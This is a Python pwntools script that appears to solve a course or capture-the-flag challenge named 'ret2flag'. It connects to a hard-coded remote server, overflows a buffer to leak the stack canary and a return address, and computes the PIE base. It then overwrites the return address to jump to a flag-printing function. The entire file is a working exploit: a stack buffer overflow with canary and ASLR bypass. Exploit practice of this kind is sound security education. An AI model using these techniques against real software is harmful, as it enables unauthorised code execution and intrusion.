#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'
context.log_level = 'error'
conn = remote('140.113.207.245', 30174)
# conn = process('./spec/project4/ret2flag/ret2flag')

conn.recvuntil(b'try\n')

payload = b'A' * 25
conn.send(payload)

res = conn.recvuntil(b"again\n")

prefix = b"Your password is AAAAAAAAAAAAAAAAAAAAAAAAA"
start = res.find(prefix)
if start == -1:
    print("[-] Failed to find output prefix")
    exit()

leak_start = start + len(prefix)
leaked = res[leak_start:leak_start+7]

canary = b'\x00' + leaked
print(f"[+] Canary = {canary.hex()}")

conn.send(b"A" * 40)
res = conn.recvuntil(b"again\n")

prefix = b"A" * 40
start = res.find(prefix)
if start == -1:
    print("[-] Failed to find overflow pattern")
    exit()

leaked_ret = res[start + len(prefix):start + len(prefix) + 6].ljust(8, b"\x00")
ret_addr = u64(leaked_ret)
print(f"[+] Leaked return address = {hex(ret_addr)}")

pie_base = ret_addr - 0x1476
putFlag_addr = pie_base + 0x1269
print(f"[+] PIE base = {hex(pie_base)}")
print(f"[+] putFlag address = {hex(putFlag_addr)}")

payload = flat(
    b'A' * 24,
    canary,
    b'A' * 8,
    putFlag_addr,
)

conn.send(payload)
conn.recvuntil(b"again\n")
conn.send(payload)
conn.recvuntil(b"again\n")
conn.send(payload)
conn.recvuntil(b"again\n")

res = conn.recvline().decode("utf-8")
print(res, end="")

if "FLAG{" in res:
    print("[+] Got flag!")
else:
    print("[-] No flag received.")
